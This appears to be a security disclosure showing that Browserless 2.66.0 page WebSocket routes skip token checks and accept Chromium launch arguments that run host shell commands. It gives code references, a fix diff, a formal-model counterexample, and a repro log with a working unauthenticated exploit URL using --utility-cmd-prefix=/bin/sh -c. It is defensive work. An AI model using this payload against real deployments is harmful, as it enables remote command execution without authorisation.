# Browserless page route skips token auth and runs host commands through launch arguments

`@browserless.io/browserless@2.66.0` marks the Chrome and Edge page WebSocket routes `auth = false`, so a WebSocket request to `/devtools/page/BLESS-*` starts a new browser even when `TOKEN` is configured. The same request accepts a `launch` query parameter whose Chromium `args` reach Puppeteer unchanged. Supplying `--utility-cmd-prefix=/bin/sh -c ...` or `--renderer-cmd-prefix=/bin/sh -c ...` runs an arbitrary shell command as the Browserless server user before any token is checked.

## The bug

The Chrome and Edge page routes opt out of token authentication:

```js
// src/routes/chrome/ws/page.ts:4-8
export default class ChromePageWebSocketRoute extends Page {
  name = BrowserlessRoutes.ChromePageWebSocketRoute;
  browser = ChromeCDP;
  auth = false;
}
```

Token checks are skipped for routes with `auth = false` unless the non-default `STRICT_TOKEN_USE` option is set (`src/config.ts:261,355-356`). In `BrowserManager.getBrowserForRequest`, the `launch` query value is parsed at `src/browsers/index.ts:938-940` and passed to `launchForRequest`; a page path whose final segment contains `BLESS` skips the existing-page lookup at `src/browsers/index.ts:969-999` and falls through to the browser launch at `src/browsers/index.ts:1001-1016`. The parsed `args` are spread into Chromium's argv at `src/browsers/browsers.cdp.ts:459-472`:

```js
args: [
  `--remote-debugging-port=${this.port}`,
  ...(sandbox ? [] : ['--no-sandbox']),
  `--no-first-run`,
  `--disable-features=LocalNetworkAccessChecks`,
  disableComponentUpdaterArg,
  makeDefaultScreenInfoArg(options),
  ...(options.args || []),
  this.userDataDir ? `--user-data-dir=${this.userDataDir}` : '',
].filter((arg): arg is string => !!arg),
```

`applySandboxPolicy` (`src/browsers/sandbox.ts`) filters only `--no-sandbox`, `--disable-setuid-sandbox` and `--no-zygote`, so `--utility-cmd-prefix` and `--renderer-cmd-prefix` survive. Chromium passes the prefix to `/bin/sh -c` when spawning its utility or renderer process, executing the supplied command as the Browserless process user.

The repro starts the latest npm package with `TOKEN=browserless-secret`, connects with no token to a `BLESS` page WebSocket carrying a `launch` argument, completes a CDP round trip, and reads the command output file:

```console
$ BROWSERLESS_DIR=…/@browserless.io/browserless node audit/repro/browserless-page-route-rce.mjs
configured TOKEN=browserless-secret (no token sent on WebSocket)
connect=ws://127.0.0.1:41727/devtools/page/BLESS_REPRO_1797581675004?launch=%7B%22args%22%3A%5B%22--utility-cmd-prefix%3D%2Fbin%2Fsh%20-c%20id%3E%2Ftmp%2Fbrowserless-page-rce-z9Zg4T%2Frce-output.txt%22%5D%7D
upgrade=101 Switching Protocols
cdp={"id":1,"result":{"result":{"type":"number","value":2,"description":"2"}}}
marker exists=true
marker=uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),24(cdrom),27(sudo),30(dip),105(lxd),987(docker)
```

The same command also ran with `--renderer-cmd-prefix`. `@browserless.io/browserless@2.66.0` is the latest npm release as of 2026-12-18 (the npm `browserless` name is a different Microlink package), OSV returned `{}` and the repository had no GitHub security advisory. A public issue, `browserless/browserless#5770`, reports the tokenless `BLESS` page creation and cross-session CDP access at 9.4 but does not cover the `launch` argument path to host command execution; PR `#5768` (merged 2026-12-17) adds signed page URLs for unsigned page creation and is not yet in a released npm version.

CVSS 3.1 for a network-reachable Browserless deployment with a configured token: `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` = **10.0**. Scope is changed because the attacker starts in the browser-automation API and executes commands in the host Node.js/container/shell process outside the browser service boundary. If the deployment treats the Browserless process and host shell as one security authority, `S:U` scores 9.8. `STRICT_TOKEN_USE=true` blocks the route opt-out.

## The model

A page connection checks the configured token before launching a browser. The invariant: a browser launch that runs attacker-influenced `launch.args` requires a valid token.

```ts
let tested = false;
let sentToken = false;
let checkedAuth = false;
let parsedLaunch = false;
let ranCommand = false;

export function connect(withToken: boolean): void {
  if (tested) return;
  sentToken = withToken;
  checkedAuth = sentToken;
  parsedLaunch = true;
  ranCommand = true;
  tested = true;
}

export function launchRequiresAuth(): boolean {
  return !tested || !parsedLaunch || checkedAuth;
}
```

## What TLA-ts found

```text
Error: Invariant launchRequiresAuth is violated.

State 1: <Initial predicate>
/\ tested = FALSE
/\ sentToken = FALSE
/\ checkedAuth = FALSE
/\ parsedLaunch = FALSE
/\ ranCommand = FALSE

State 2: <connect(FALSE)>
/\ tested = TRUE
/\ sentToken = FALSE
/\ checkedAuth = FALSE
/\ parsedLaunch = TRUE
/\ ranCommand = TRUE
```

## The fix

Gate new page creation on the token or a short-lived signed page URL, as PR `#5768` does, so an unsigned `BLESS` request cannot launch a browser with attacker-supplied arguments:

```diff
--- a/src/routes/chrome/ws/page.ts
+++ b/src/routes/chrome/ws/page.ts
@@ -1,2 +1,10 @@
-import { BrowserlessRoutes, ChromeCDP } from '@browserless.io/browserless';
-import { default as Page, QuerySchema } from '../../../shared/page.ws.js';
+import {
+  BrowserlessRoutes,
+  ChromeCDP,
+  Request,
+} from '@browserless.io/browserless';
+import {
+  default as Page,
+  QuerySchema,
+  pageCreationAuthPolicy,
+} from '../../../shared/page.ws.js';
@@ -7,1 +15,1 @@
-  auth = false;
+  auth = (req: Request) => pageCreationAuthPolicy(this.config(), req);
--- a/src/routes/edge/ws/page.ts
+++ b/src/routes/edge/ws/page.ts
@@ -1,2 +1,10 @@
-import { BrowserlessRoutes, EdgeCDP } from '@browserless.io/browserless';
-import { default as Page, QuerySchema } from '../../../shared/page.ws.js';
+import {
+  BrowserlessRoutes,
+  EdgeCDP,
+  Request,
+} from '@browserless.io/browserless';
+import {
+  default as Page,
+  QuerySchema,
+  pageCreationAuthPolicy,
+} from '../../../shared/page.ws.js';
@@ -7,1 +15,1 @@
-  auth = false;
+  auth = (req: Request) => pageCreationAuthPolicy(this.config(), req);
```
